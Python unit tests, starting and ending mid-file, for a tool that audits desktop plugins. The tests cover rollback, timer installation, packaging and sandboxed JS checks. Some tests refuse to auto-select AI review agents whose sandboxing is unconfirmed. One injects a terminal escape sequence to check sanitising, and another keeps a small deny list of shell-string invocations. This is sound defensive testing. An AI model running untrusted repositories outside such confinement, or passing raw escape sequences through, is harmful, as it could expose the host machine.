        reg["plugins"]["demo"]["candidate"] = {
            "commit": SHA_B, "seen_at": og.now_iso(),
            "reviewed": False, "report": None, "diff": None}
        og.save_registry(reg)

        self.run_check_resolving(lambda pid: SHA_A)

        entry = self.entry()
        self.assertIsNone(entry["candidate"])
        self.assertIn("last_checked", entry)

    def test_candidate_untouched_when_remote_fails(self):
        """Nothing was learned about upstream, so the pending candidate stands."""
        target = self.make_plugin()
        self.write_registry(og.tree_digest(target))
        reg = og.load_registry()
        reg["plugins"]["demo"]["candidate"] = {
            "commit": SHA_B, "seen_at": og.now_iso(),
            "reviewed": True, "report": "audited", "diff": None}
        og.save_registry(reg)

        self.run_check_offline()

        candidate = self.entry()["candidate"]
        self.assertIsNotNone(candidate, "a failed poll must not discard the candidate")
        self.assertEqual(candidate["commit"], SHA_B)
        self.assertTrue(candidate["reviewed"])

    def test_failed_poll_does_not_stamp_last_checked(self):
        """`summary` must not show a plugin as freshly polled after a failure."""
        target = self.make_plugin()
        self.write_registry(og.tree_digest(target))

        self.run_check_offline()

        self.assertNotIn("last_checked", self.entry())


class TestRollbackRestoresReport(GuardTestCase):
    """The report has to travel with the commit it audited."""

    def rollback_to(self, history, to=None):
        """cmd_rollback with fetch/install stubbed: no network, no file surgery."""
        target = self.make_plugin()
        og.REGISTRY_PATH.parent.mkdir(parents=True, exist_ok=True)
        og.save_registry({"version": og.REGISTRY_VERSION, "plugins": {"demo": {
            "remote": "https://github.com/x/demo", "ref": "refs/heads/main",
            "approved_commit": SHA_B, "approved_at": og.now_iso(),
            "approved_by": "test", "tree_digest": og.tree_digest(target),
            "drift": False, "candidate": None,
            "report": "audit of the NEWER commit b", "history": history}}})

        real_fetch, real_install = og.fetch_commit, og.install_pinned
        og.fetch_commit = lambda url, sha, dest: Path(dest).mkdir(parents=True, exist_ok=True)
        og.install_pinned = lambda pid, tree: "v2:" + "c" * 64
        self.addCleanup(lambda: setattr(og, "fetch_commit", real_fetch))
        self.addCleanup(lambda: setattr(og, "install_pinned", real_install))

        out = io.StringIO()
        real_out, sys.stdout = sys.stdout, out
        try:
            rc = og.cmd_rollback(types.SimpleNamespace(id="demo", to=to, list=False, yes=True))
        finally:
            sys.stdout = real_out
        self.assertEqual(rc, 0)
        return self.entry()

    def test_rollback_restores_the_historical_report(self):
        entry = self.rollback_to([{
            "commit": SHA_A, "replaced_at": og.now_iso(),
            "report": "audit of commit a", "tree_digest": "v2:" + "a" * 64}])
        self.assertEqual(entry["approved_commit"], SHA_A)
        self.assertEqual(entry["report"], "audit of commit a")

    def test_rollback_clears_report_when_history_item_had_explicit_none(self):
        """Absent must win over stale: no report is safer than the wrong report."""
        entry = self.rollback_to([{
            "commit": SHA_A, "replaced_at": og.now_iso(),
            "report": None, "tree_digest": "v2:" + "a" * 64}])
        self.assertEqual(entry["approved_commit"], SHA_A)
        self.assertIsNone(entry["report"])

    def test_rollback_clears_report_when_history_item_omits_the_key(self):
        """The realistic shape: history written by an older build, or by a pin
        that never had a report, has no "report" key at all — distinct from a
        key explicitly set to None, and the case a .get() default could hide."""
        item = {"commit": SHA_A, "replaced_at": og.now_iso(),
                "tree_digest": "v2:" + "a" * 64}
        self.assertNotIn("report", item)

        entry = self.rollback_to([item])

        self.assertEqual(entry["approved_commit"], SHA_A)
        self.assertIn("report", entry, "the key must be written, not left stale")
        self.assertIsNone(entry["report"])

    def test_rollback_report_never_belongs_to_the_commit_left_behind(self):
        for report in ("audit of commit a", None):
            with self.subTest(report=report):
                entry = self.rollback_to([{
                    "commit": SHA_A, "replaced_at": og.now_iso(),
                    "report": report, "tree_digest": "v2:" + "a" * 64}])
                self.assertNotEqual(entry["report"], "audit of the NEWER commit b")

    def test_explicit_target_selects_that_items_report(self):
        sha_c = "c" * 40
        entry = self.rollback_to(
            [{"commit": SHA_A, "replaced_at": og.now_iso(), "report": "audit of a"},
             {"commit": sha_c, "replaced_at": og.now_iso(), "report": "audit of c"}],
            to=SHA_A)
        self.assertEqual(entry["approved_commit"], SHA_A)
        self.assertEqual(entry["report"], "audit of a")

    def test_the_commit_left_behind_keeps_its_report_in_history(self):
        entry = self.rollback_to([{
            "commit": SHA_A, "replaced_at": og.now_iso(), "report": "audit of commit a"}])
        rolled_from = [h for h in entry["history"] if h["commit"] == SHA_B]
        self.assertEqual(len(rolled_from), 1)
        self.assertEqual(rolled_from[0]["report"], "audit of the NEWER commit b")


class TestCodexFailsClosed(GuardTestCase):
    """Codex's read-only sandbox is documented but unverified for --add-dir.

    The hardening flags are consumed as guarantees, so an inferred one has to be
    recorded as absent; that is what keeps codex out of automatic selection.
    """

    def setUp(self):
        super().setUp()
        self.tree = self.tmp / "tree"
        self.tree.mkdir()
        (self.tree / "f.txt").write_text("hi")

    def installed(self, *names):
        og.shutil.which = lambda b: ("/usr/bin/" + b) if b in names else None

    def audit(self, agent=None, allow=False):
        report, ok, _q, used = og.run_ai_audit(
            self.tree, "demo", SHA_B, None, None, agent=agent, allow_unsafe=allow)
        return ok, used, report

    def test_unconfirmed_guarantees_are_recorded_as_false(self):
        hardening = og.AGENT_PROFILES["codex"]["hardening"]
        self.assertFalse(hardening["read_only_enforced"])
        self.assertFalse(hardening["network_blocked"])

    def test_codex_is_unsafe(self):
        self.assertIn("codex", og.UNSAFE_AGENTS)

    def test_codex_is_never_auto_selected(self):
        self.installed("codex")
        ok, used, report = self.audit()
        self.assertFalse(ok)
        self.assertIsNone(used, "codex must not be picked automatically")
        self.assertIn("`codex`", report, "the installed agent must be named")

    def test_codex_named_alone_is_refused(self):
        """ok=False is the refusal; the name comes back only to say what was refused
        (and reaching the CLI would have tripped the subprocess stub)."""
        self.installed("codex")
        ok, _used, report = self.audit(agent="codex")
        self.assertFalse(ok)
        self.assertIn("--allow-unsafe-agent", report)
        self.assertIn("does not have confirmed host-safety guarantees", report)

    def test_refusal_wording_does_not_overstate_the_gap(self):
        """Codex's confinement is unverified, not proven impossible. The refusal
        must not assert an exposure that has not been demonstrated."""
        self.installed("codex")
        _ok, _used, report = self.audit(agent="codex")
        self.assertIn("may let the reviewed repository reach this machine", report)
        for overstatement in ("cannot be confined", "would let"):
            self.assertNotIn(overstatement, report)

    def test_unavailable_message_wording_does_not_overstate_the_gap(self):
        """Same intent as before, against the reworded message.

        The old wording ("<agent> ... does not have confirmed host-safety
        guarantees") was per-agent; the message is now about the whole set, so
        the phrasing moved. What must not move is the modality: unconfirmed, so
        triage *may* expose the host — not a demonstrated exposure.
        """
        self.installed("codex")
        _ok, _used, report = self.audit()
        self.assertIn("no supported AI CLI confirms", report)
        self.assertIn("may let the reviewed repository reach this machine", report)
        for overstatement in ("cannot be confined", "would let"):
            self.assertNotIn(overstatement, report)

    def test_allow_unsafe_agent_help_is_accurate(self):
        parser = og.build_parser()
        help_text = parser.format_help()
        action = next(
            a for a in parser._subparsers._group_actions[0].choices["review"]._actions
            if a.dest == "allow_unsafe_agent")
        self.assertIn("without confirmed host-safety guarantees", action.help)
        self.assertIn("may then let", action.help)
        self.assertNotIn("cannot be confined", action.help)
        self.assertIsNotNone(help_text)

    def test_codex_requires_both_the_name_and_the_override(self):
        self.installed("codex")
        with self.assertRaises(SubprocessLaunched):
            self.audit(agent="codex", allow=True)

    def test_override_alone_does_not_auto_select_codex(self):
        self.installed("codex")
        ok, used, _ = self.audit(allow=True)
        self.assertFalse(ok)
        self.assertIsNone(used)

    def test_codex_adapter_is_still_supported(self):
        """Failing closed is a gate, not a removal."""
        self.assertIn("codex", og.AGENT_PROFILES)
        self.assertIn("codex", og.AGENT_PREFERENCE_ORDER)
        self.assertTrue(callable(og.AGENT_PROFILES["codex"]["build_argv"]))

    def test_claude_does_not_auto_select_over_codex_either(self):
        """claude used to win this race. Now nobody enters it without an opt-in."""
        self.installed("claude", "codex")
        ok, used, report = self.audit()
        self.assertFalse(ok)
        self.assertIsNone(used)
        for name in ("`claude`", "`codex`"):
            self.assertIn(name, report)


class TestInstallTimerFailsLoudly(GuardTestCase):
    """A timer that silently failed to enable means no unattended checking.

    systemctl is never actually invoked here; the stub records argv and returns
    whatever the case under test needs.
    """

    def setUp(self):
        super().setUp()
        self.calls = []
        self.widget_calls = 0
        self._real_widget = og.install_bar_widget

        def fake_widget():
            self.widget_calls += 1
            return (True, "widget installed")

        og.install_bar_widget = fake_widget
        self.addCleanup(lambda: setattr(og, "install_bar_widget", self._real_widget))

    def stub_systemctl(self, results):
        """results: list of (returncode, stderr) per systemctl call, in order."""
        def fake_run(argv, **kwargs):
            self.calls.append(list(argv))
            self.assertEqual(argv[0], "systemctl", "only systemctl should be run here")
            self.assertTrue(kwargs.get("capture_output"), "stderr must be captured")
            rc, stderr = results[len(self.calls) - 1]
            return subprocess_result(argv, rc, stderr)

        og.subprocess.run = fake_run
        self.addCleanup(lambda: setattr(og.subprocess, "run", _deny_subprocess))

    def run_install(self):
        out = io.StringIO()
        real_out, sys.stdout = sys.stdout, out
        try:
            rc = og.cmd_install_timer(types.SimpleNamespace())
        finally:
            sys.stdout = real_out
        return rc, out.getvalue()

    def run_install_expecting_failure(self):
        """Capture stdout *and* the exception separately.

        Asserting on stdout inside `with assertRaises(...)` after the raising
        call is unreachable — the exception leaves the block before the
        assertion runs, so such a test passes no matter what was printed.
        """
        out = io.StringIO()
        real_out, sys.stdout = sys.stdout, out
        try:
            og.cmd_install_timer(types.SimpleNamespace())
        except og.GuardError as exc:
            return exc, out.getvalue()
        finally:
            sys.stdout = real_out
        self.fail("cmd_install_timer returned normally; expected GuardError")

    def test_success_path_enables_the_timer(self):
        self.stub_systemctl([(0, ""), (0, "")])
        rc, out = self.run_install()
        self.assertEqual(rc, 0)
        self.assertIn("Installed and enabled", out)
        self.assertEqual(len(self.calls), 2)
        self.assertEqual(self.calls[0][:3], ["systemctl", "--user", "daemon-reload"])
        self.assertIn("enable", self.calls[1])

    def test_daemon_reload_failure_raises(self):
        self.stub_systemctl([(1, "Failed to connect to bus")])
        with self.assertRaises(og.GuardError) as cm:
            self.run_install()
        self.assertIn("reload the systemd user manager", str(cm.exception))
        self.assertEqual(len(self.calls), 1, "must not try to enable after a failed reload")

    def test_enable_failure_raises(self):
        self.stub_systemctl([(0, ""), (1, "Unit omarchy-guard-check.timer not found")])
        with self.assertRaises(og.GuardError) as cm:
            self.run_install()
        self.assertIn("enable the omarchy-guard-check timer", str(cm.exception))

    def test_failure_never_claims_success(self):
        """stdout is captured independently of the exception, so the 'not printed'
        half of this assertion actually executes."""
        self.stub_systemctl([(0, ""), (2, "boom")])

        exc, out = self.run_install_expecting_failure()

        self.assertIn("NOT", str(exc), "must say the timer is not enabled")
        self.assertNotIn("Installed and enabled", out)
        self.assertNotIn("Status:", out)

    def test_widget_install_runs_once_on_success(self):
        self.stub_systemctl([(0, ""), (0, "")])
        rc, _out = self.run_install()
        self.assertEqual(rc, 0)
        self.assertEqual(self.widget_calls, 1)

    def test_widget_install_skipped_after_daemon_reload_failure(self):
        """Nothing downstream of the failed step may run."""
        self.stub_systemctl([(1, "Failed to connect to bus")])
        self.run_install_expecting_failure()
        self.assertEqual(self.widget_calls, 0)

    def test_widget_install_skipped_after_enable_failure(self):
        self.stub_systemctl([(0, ""), (1, "Unit not found")])
        self.run_install_expecting_failure()
        self.assertEqual(self.widget_calls, 0)

    def test_surfaced_stderr_is_sanitized(self):
        """systemctl stderr is subprocess output, not trusted terminal text."""
        self.stub_systemctl([(1, f"boom{ESC}[2Jcleared")])
        exc, _out = self.run_install_expecting_failure()
        message = str(exc)
        self.assertNotIn(ESC, message)
        self.assertIn("boom", message)

    def test_surfaced_stderr_is_length_bounded(self):
        """A subprocess can emit unbounded stderr; the error text must not.

        The tail marker proves truncation happened rather than the message
        merely being long, and the escape proves sanitising survives it.
        """
        tail = "TAIL_MARKER_SHOULD_NOT_APPEAR"
        noisy = f"HEAD_MARKER{ESC}[2J" + ("x" * 5000) + tail
        self.stub_systemctl([(0, ""), (1, noisy)])

        exc, _out = self.run_install_expecting_failure()
        message = str(exc)

        self.assertNotIn(ESC, message, "control characters must be stripped")
        self.assertNotIn(tail, message, "stderr must be truncated, not echoed whole")
        self.assertIn("HEAD_MARKER", message, "the useful head of stderr should survive")
        # The bound applies to the interpolated stderr, not the whole sentence.
        # safe_text keeps `limit` characters and appends "…" to mark the cut, so
        # 500 content characters render as 501.
        systemctl_line = message.split("systemctl: ", 1)[1]
        self.assertEqual(len(systemctl_line), 501)
        self.assertTrue(systemctl_line.endswith("…"), "truncation must be visible")
        self.assertEqual(len(systemctl_line.rstrip("…")), 500)
        self.assertLess(len(message), 1000, "the whole error must stay readable")

    def test_exit_code_is_reported(self):
        self.stub_systemctl([(0, ""), (5, "")])
        exc, _out = self.run_install_expecting_failure()
        self.assertIn("exited 5", str(exc))


REPO_ROOT = GUARD.parent
_real_guard_root = og._guard_root
_real_renameat2 = og._renameat2_noreplace
_real_make_private_dir = og._make_private_dir
_real_open_dir_nofollow = og._open_dir_nofollow


class MarketplaceTestCase(GuardTestCase):
    """Shared helpers: an isolated HOME and a fake plugin layout on disk."""

    def setUp(self):
        super().setUp()
        self.home = self.tmp / "home"
        self.home.mkdir()
        self._real_home = og.HOME
        og.HOME = self.home
        self.addCleanup(lambda: setattr(og, "HOME", self._real_home))
        self._real_env = dict(os.environ)
        os.environ["XDG_CONFIG_HOME"] = str(self.home / ".config")
        self.addCleanup(lambda: (os.environ.clear(), os.environ.update(self._real_env)))

    def fake_install(self, root, with_cli=True, git=False):
        """Build a plugin layout: the real payload, optionally CLI/.git.

        Derived from WIDGET_COPY_FILES rather than a hand-written list, so a
        fixture cannot quietly stop matching what the guard actually installs —
        which is how the missing ExeFallback.js went unnoticed.
        """
        root.mkdir(parents=True, exist_ok=True)
        for rel in og.WIDGET_COPY_FILES:
            dest = root / rel
            dest.parent.mkdir(parents=True, exist_ok=True)
            dest.write_bytes((REPO_ROOT / rel).read_bytes())
        if with_cli:
            (root / "omarchy-guard").write_text("#!/usr/bin/env python3\n")
            (root / "omarchy-guard").chmod(0o755)
        if git:
            (root / ".git").mkdir(exist_ok=True)
        return root


class TestRootManifest(GuardTestCase):
    """The marketplace installs whatever the root manifest declares."""

    def manifest(self):
        return json.loads((REPO_ROOT / "manifest.json").read_text())

    def test_exactly_one_manifest_in_the_repo(self):
        found = sorted(
            str(q.relative_to(REPO_ROOT))
            for q in REPO_ROOT.rglob("manifest.json")
            if ".git" not in q.parts)
        self.assertEqual(found, ["manifest.json"])

    def test_nested_widget_manifest_is_gone(self):
        self.assertFalse((REPO_ROOT / "widget" / "manifest.json").exists())

    def test_schema_and_identity(self):
        m = self.manifest()
        self.assertEqual(m["schemaVersion"], 1)
        self.assertEqual(m["id"], "io.github.vltic.guard")
        self.assertEqual(m["kinds"], ["bar-widget"])
        self.assertEqual(m["version"], "1.1.0")

    def test_no_cloned_from(self):
        self.assertNotIn("omarchy", self.manifest())
        self.assertNotIn("clonedFrom", json.dumps(self.manifest()))

    def test_bar_widget_entry_point_exists_and_is_safe(self):
        ep = self.manifest()["entryPoints"]["barWidget"]
        self.assertEqual(ep, "widget/BarWidget.qml")
        self.assertFalse(ep.startswith("/"))
        self.assertNotIn("..", ep)
        self.assertNotIn("\n", ep)
        self.assertTrue((REPO_ROOT / ep).is_file())

    def test_panel_is_reachable_from_the_entry_point(self):
        """BarWidget loads Panel.qml as a sibling, so they must stay together."""
        self.assertTrue((REPO_ROOT / "widget" / "Panel.qml").is_file())
        self.assertIn('Qt.resolvedUrl("Panel.qml")',
                      (REPO_ROOT / "widget" / "BarWidget.qml").read_text())

    def test_no_symlinks_anywhere(self):
        """omarchy-plugin-validate refuses symlinks inside a plugin folder."""
        links = [str(q) for q in REPO_ROOT.rglob("*")
                 if ".git" not in q.parts and q.is_symlink()]
        self.assertEqual(links, [])


class TestReleasePackaging(GuardTestCase):
    """What has to be in the repository for a release to actually work.

    Both of these were real gaps: a runtime dependency that existed on the
    developer's disk but was not part of the payload, and agent configuration
    that only a per-machine global gitignore kept out of the repo.
    """

    def test_every_payload_file_exists_in_the_repository(self):
        """A file listed in the payload but absent here ships a broken plugin."""
        for rel in og.WIDGET_COPY_FILES:
            path = REPO_ROOT / rel
            with self.subTest(file=rel):
                self.assertTrue(path.is_file(), f"{rel} is missing from the repository")
                self.assertFalse(path.is_symlink())
                self.assertGreater(path.stat().st_size, 0, f"{rel} is empty")

    def test_every_relative_qml_import_is_in_the_payload(self):
        """Derived from the QML, so a new import cannot be forgotten."""
        for rel in og.WIDGET_COPY_FILES:
            if not rel.endswith(".qml"):
                continue
            text = (REPO_ROOT / rel).read_text()
            deps = set(re.findall(r'import\s+"([^"]+\.js)"', text))
            deps |= set(re.findall(r'Qt\.resolvedUrl\("([^"]+\.qml)"\)', text))
            for dep in deps:
                with self.subTest(qml=rel, dep=dep):
                    self.assertIn(f"widget/{dep}", og.WIDGET_COPY_FILES,
                                  f"{rel} imports {dep}, which the payload omits")

    def test_the_repository_ignores_agent_configuration(self):
        """Guard's own audit calls a shipped .claude/ a serious finding.

        `omarchy plugin add` clones whatever is tracked, straight into a
        directory the shell trusts — so this cannot be left to whichever global
        gitignore happens to be configured on the author's machine.
        """
        ignored = self.ignore_patterns()
        for name in sorted(og.AGENT_CONFIG_NAMES):
            if name == ".github":
                continue      # CI workflows are legitimate, committable content
            with self.subTest(name=name):
                self.assertIn(name.lower().rstrip("/"), ignored,
                              f"{name} is recognised as agent config but is not ignored")

    @staticmethod
    def ignore_patterns():
        """The actual patterns in .gitignore, lowercased; comments excluded.

        Matching the raw file text would let a comment *about* a pattern stand
        in for the pattern, which is how a rule ends up documented but absent.
        """
        return "\n".join(
            line.strip().rstrip("/").lower()
            for line in (REPO_ROOT / ".gitignore").read_text().splitlines()
            if line.strip() and not line.lstrip().startswith("#"))

    def test_the_ignore_rule_does_not_swallow_ci_workflows(self):
        """.github is in AGENT_CONFIG_NAMES but must stay committable."""
        self.assertNotIn(".github", self.ignore_patterns())
        self.assertIn(".github", str(og.AGENT_CONFIG_NAMES),
                      "the audit must still quarantine it during a review")

    def test_no_agent_configuration_is_present_to_be_committed(self):
        tracked_looking = [
            str(q.relative_to(REPO_ROOT)) for q in REPO_ROOT.rglob("*")
            if ".git" not in q.parts and q.name.lower() in og.AGENT_CONFIG_NAMES
        ]
        for found in tracked_looking:
            with self.subTest(path=found):
                # Present on disk is fine; what matters is that .gitignore
                # covers it, which the test above asserts. Nothing may be
                # present that .gitignore does not name.
                self.assertIn(found.split("/")[0].rstrip("/").lower(),
                              self.ignore_patterns(),
                              f"{found} would be committed into the plugin")


class TestWidgetExecutableResolution(GuardTestCase):
    """Panel.qml must find the bundled CLI without a shell and without ~/.local/bin."""

    def panel(self):
        return (REPO_ROOT / "widget" / "Panel.qml").read_text()

    def test_resolves_relative_to_the_plugin_files(self):
        src = self.panel()
        self.assertIn('Qt.resolvedUrl("../")', src)
        self.assertIn('pluginRoot + "omarchy-guard"', src)

    def test_percent_encoding_is_decoded_for_paths_with_spaces(self):
        """A plugin dir containing a space arrives as %20 in a file:// URL."""
        self.assertIn("decodeURIComponent", self.panel())

    def test_user_link_remains_a_fallback_not_the_only_source(self):
        src = self.panel()
        self.assertIn(".local/bin/omarchy-guard", src)
        self.assertIn("exeCandidates", src)

    def test_invocation_is_an_argv_array_never_a_shell_string(self):
        src = self.panel()
        self.assertIn("command: [root.guardExe,", src)
        for shellism in ('"sh"', '"bash"', '"-c"', "sh -c"):
            self.assertNotIn(shellism, src)

    def test_url_to_path_logic_handles_spaces(self):
        """Mirror of Panel.qml's urlToPath, so the space case is actually exercised."""
        from urllib.parse import unquote

        def url_to_path(u):
            return unquote(u[7:] if u.startswith("file://") else u)

        self.assertEqual(
            url_to_path("file:///home/user/.config/omarchy/plugins/my%20plugin/widget/"),
            "/home/user/.config/omarchy/plugins/my plugin/widget/")


class JsEngineMixin:
    """Run a script in every installed JS engine, each fully confined.

    Both engines are exercised when both are installed. Picking whichever came
    first meant Deno's confinement was asserted with a Node-shaped harness
    (`require`, `child_process`, `net`) that Deno does not even define — every
    probe "failed", the assertions passed, and nothing about Deno was proven.
    """

    ENGINES = {
        name: shutil.which(name) for name in ("node", "deno")
        if shutil.which(name)
    }

    # How each engine reports "the permission system said no", as distinct from
    # an ordinary failure. Both were checked against a permitted run: Node says
    # ECONNREFUSED and Deno says ConnectionRefused once the grant is given, so
    # neither marker can be produced by a merely unreachable peer.
    DENIAL_MARKER = {"node": "ERR_ACCESS_DENIED", "deno": "NotCapable"}

    # One exception, and it is still a permission-system denial: `--permission`
    # switches process.dlopen off wholesale rather than checking it per call, so
    # Node reports ERR_DLOPEN_DISABLED. Verified against a permitted run — with
    # --allow-addons the same probe reaches the loader and reports
    # ERR_DLOPEN_FAILED instead, so this marker cannot appear when addons are
    # allowed.
    VECTOR_MARKER = {("node", "addons_ffi"): "ERR_DLOPEN_DISABLED"}

    def denial_marker(self, engine, vector):
        return self.VECTOR_MARKER.get((engine, vector), self.DENIAL_MARKER[engine])

    def engines(self):
        if not self.ENGINES:
            self.skipTest("no JS engine (node/deno) available")
        return sorted(self.ENGINES)

    def engine_argv(self, engine, script):
        """Least-privilege invocation for this engine.

        node: --permission denies filesystem writes, unrelated reads, child
        processes, worker threads, native addons/FFI, WASI, the inspector and
        the network; only the one --allow-fs-read for the generated harness is
        granted.

        deno: every capability is denied by default and no --allow-* is passed
        at all — not even a read grant, since the entry module is loaded before
        the permission check applies. --no-prompt turns an attempted escalation
        into an error instead of a question, and the --no-config/--no-lock/
        --no-npm/--no-remote quartet keeps the run from picking up anything
        outside the single generated file.
        """
        exe = self.ENGINES[engine]
        if engine == "deno":
            return [exe, "run", "--no-prompt", "--no-config", "--no-lock",
                    "--no-npm", "--no-remote", str(script)]
        return [exe, "--permission", f"--allow-fs-read={script}", str(script)]

    def run_engine(self, engine, script_path):
        return _real_subprocess_run(
            self.engine_argv(engine, script_path),
            capture_output=True, text=True, timeout=30,
            # Minimal environment: nothing from this shell leaks into the engine.
            env={"PATH": "/usr/bin", "NO_COLOR": "1"},
            # No inherited stdin to read from and no inherited descriptors to
            # reach through; close_fds is the default but is stated so a future
            # edit cannot quietly drop it.
            stdin=subprocess.DEVNULL, close_fds=True,
            cwd=str(self.tmp),
        )

    def run_js(self, engine, script, name="harness.js"):
        """Run the shipped module plus a harness; return its parsed JSON output."""
        harness = self.tmp / f"{engine}-{name}"
        harness.write_text(self.JS.read_text() + "\n" + script)
        proc = self.run_engine(engine, harness)
        self.assertEqual(proc.returncode, 0, proc.stderr)
        return json.loads(proc.stdout.strip().splitlines()[-1])


class TestExeFallbackDecisions(JsEngineMixin, GuardTestCase):
    """Execute the shipped fallback logic, don't just read it.

    Quickshell's Process does not emit `exited` when QProcess reports
    FailedToStart — only `running` flips back to false. An earlier version
    keyed the fallback off exit codes 127/126, which are never delivered in
    that case, so a missing bundled executable never fell back. Text-level
    assertions could not have caught that; these drive the real decision
    functions through a harness that models the signal order Quickshell uses.
    """

    JS = REPO_ROOT / "widget" / "ExeFallback.js"

    def each(self, script):
        for engine in self.engines():
            with self.subTest(engine=engine):
                yield engine, self.run_js(engine, script)

    def test_failed_to_start_advances_to_the_next_candidate(self):
        """running true -> false with NO exited: the exact FailedToStart shape."""
        for _engine, out in self.each(
                "console.log(JSON.stringify(decideOnStopped(0, 2, false)))"):
            self.assertEqual(out, {"action": "retry", "index": 1})

    def test_a_real_exit_never_triggers_a_fallback(self):
        """The program ran; whatever it returned stands, including failures."""
        for _engine, out in self.each(
                "console.log(JSON.stringify(decideOnStopped(0, 2, true)))"):
            self.assertEqual(out["action"], "done")
            self.assertEqual(out["index"], 0)

    def test_last_candidate_failing_to_start_gives_up(self):
        for _engine, out in self.each(
                "console.log(JSON.stringify(decideOnStopped(1, 2, false)))"):
            self.assertEqual(out["action"], "fail")

    def test_advancing_is_compare_and_set(self):
        """Two processes failing on the same candidate must advance past it once.

        Advancing unconditionally would skip a candidate whenever the summary
        and the check both discovered the same executable was unlaunchable.
        """
        script = """
        console.log(JSON.stringify({
          fresh:        advanceFrom(0, 0, 2),
          alreadyMoved: advanceFrom(1, 0, 2),
          atTheEnd:     advanceFrom(1, 1, 2),
          single:       advanceFrom(0, 0, 1)
        }))
        """
        for _engine, out in self.each(script):
            self.assertEqual(out, {"fresh": 1, "alreadyMoved": 1,
                                   "atTheEnd": 1, "single": 0})

    def test_a_superseded_deferred_retry_is_dropped(self):
        script = """
        console.log(JSON.stringify({
          current:   deferredRetryIsStale(3, 3, false),
          superseded:deferredRetryIsStale(2, 3, false),
          running:   deferredRetryIsStale(3, 3, true),
          both:      deferredRetryIsStale(2, 3, true)
        }))
        """
        for _engine, out in self.each(script):
            self.assertEqual(out, {"current": False, "superseded": True,
                                   "running": True, "both": True})

    def test_full_quickshell_signal_sequence_reaches_the_fallback(self):
        """End-to-end: candidate 0 fails to start, candidate 1 runs and exits."""
        script = """
        var candidates = ["/plugin/omarchy-guard", "/home/u/.local/bin/omarchy-guard"]
        var index = 0, sawExit = false, launches = [], settled = null
        function launch() {
          launches.push(candidates[index])
          sawExit = false
          // Quickshell: FailedToStart emits NO exited, only running -> false.
          var startsOk = candidates[index].indexOf("/plugin/") !== 0
          if (startsOk) { sawExit = true; settled = candidates[index] }
          var d = decideOnStopped(index, candidates.length, sawExit)
          if (d.action === "retry") { index = advanceFrom(index, index, candidates.length); launch() }
        }
        launch()
        console.log(JSON.stringify({launches: launches, settled: settled}))
        """
        for _engine, out in self.each(script):
            self.assertEqual(out["launches"],
                             ["/plugin/omarchy-guard", "/home/u/.local/bin/omarchy-guard"])
            self.assertEqual(out["settled"], "/home/u/.local/bin/omarchy-guard")

    # ---- the two Processes must not corrupt each other ----------------------

    # A model of Panel.qml's wiring, driven by the shipped decision functions.
    # It reproduces the parts that cannot be run here (Quickshell's Process
    # signal order, Qt.callLater deferral) and nothing else, so what it proves
    # is that the *logic* is sound — see TestPanelProcessWiring for the
    # assertions that the QML really is wired this way.
    MODEL = """
    // A model of Panel.qml's wiring in the same order the QML performs it.
    //
    // The ordering is the point. A model that reset the attempt state on a
    // simulated running=true callback would pass while production failed,
    // because QProcess emits no running=true for FailedToStart. So `launch`
    // below mirrors launchSummary/launchCheck exactly: beginAttempt first, then
    // the launch, and the stopped edge is the only signal handled afterwards.
    function Panel(candidates, launchable, exitCode) {
      this.candidates = candidates
      this.launchable = launchable
      this.exitCode = exitCode === undefined ? 0 : exitCode
      this.exeIndex = 0
      this.exeExhausted = false
      this.exeResolved = false
      this.gaveUp = 0               // how many times resolution ran out
      this.checking = false
      this.checkPending = false
      this.checkError = ""
      this.loaded = false
      this.loadError = ""
      this.deferred = []
      this.launches = []            // [proc, candidate] in order
      this.procs = {
        summary: {running: false, sawExit: false, launchIndex: 0, token: 0},
        check:   {running: false, sawExit: false, launchIndex: 0, token: 0}
      }
    }

    // launchSummary / launchCheck: the only place `running = true` happens.
    Panel.prototype.launch = function(which) {
      var p = this.procs[which]
      if (p.running) return false
      var a = beginAttempt(this.exeIndex, p.token)
      p.launchIndex = a.launchIndex
      p.sawExit = a.sawExit
      p.token = a.token
      p.running = true
      var exe = this.candidates[Math.min(p.launchIndex, this.candidates.length - 1)]
      this.launches.push([which, exe])
      // Quickshell: a process that really starts emits `exited`. FailedToStart
      // emits nothing at all — not even running=true — before running drops
      // back to false.
      if (this.launchable.indexOf(exe) >= 0) {
        p.sawExit = true
        this.onExited(which, this.exitCode)
      }
      p.running = false
      this.onStopped(which)
      return true
    }

    Panel.prototype.exeSettled = function() {
      this.exeResolved = true
      if (this.checkPending) this.startCheck()
    }

    Panel.prototype.exeGaveUp = function() {
      this.gaveUp += 1
      this.exeExhausted = true
      this.exeResolved = true
      if (this.checkPending) {
        this.checkPending = false
        this.checking = false
        this.checkError = "omarchy-guard could not be found or run"
      }
    }

    Panel.prototype.onExited = function(which, code) {
      if (which === "check") {
        this.checking = false
        this.checkError = code === 0 ? "" : "the check did not complete"
        this.exeSettled()
        this.refresh()
        return
      }
      this.exeSettled()
      // Stands in for applySummary: the summary produced its data.
      if (code === 0) { this.loaded = true }
      else if (!this.loaded) { this.loaded = true; this.loadError = "could not be run" }
    }

    Panel.prototype.onStopped = function(which) {
      var p = this.procs[which]
      if (p.sawExit) return
      var d = decideOnStopped(p.launchIndex, this.candidates.length, false)
      if (d.action === "retry") {
        this.exeIndex = advanceFrom(this.exeIndex, p.launchIndex, this.candidates.length)
        if (this.exeIndex > p.launchIndex) {
          var token = p.token, self = this
          this.deferred.push(function() {
            if (deferredRetryIsStale(token, self.procs[which].token,
                                     self.procs[which].running)) return
            self.launch(which)
          })
          return
        }
      }
      if (which === "check") {
        this.checking = false
        this.checkError = "omarchy-guard could not be found or run"
        this.exeGaveUp()
        return
      }
      this.exeGaveUp()
      if (!this.loaded) {
        this.loaded = true
        this.loadError = "omarchy-guard could not be found or run"
      }
    }

    Panel.prototype.drain = function() {
      var guard = 0
      while (this.deferred.length) {
        if (++guard > 50) throw new Error("deferred retries did not settle")
        this.deferred.shift()()
      }
    }

    Panel.prototype.refresh = function() { return this.launch("summary") }

    Panel.prototype.startCheck = function() {
      if (this.procs.check.running) return
      this.checkPending = false
      this.checking = true
      this.checkError = ""
      this.launch("check")
    }

    Panel.prototype.runCheck = function() {
      if (this.checking || this.checkPending || this.procs.check.running) return
      if (this.exeExhausted) {
        this.checkError = "omarchy-guard could not be found or run"
        return
      }
      if (!this.exeResolved) { this.checkPending = true; this.refresh(); return }
      this.startCheck()
    }

    // Only summary launches, for assertions that do not care about the
    // refresh a completed check triggers.
    Panel.prototype.launchedBy = function(which) {
      return this.launches.filter(function(l) { return l[0] === which })
                          .map(function(l) { return l[1] })
    }
    """

    def model_js(self, script):
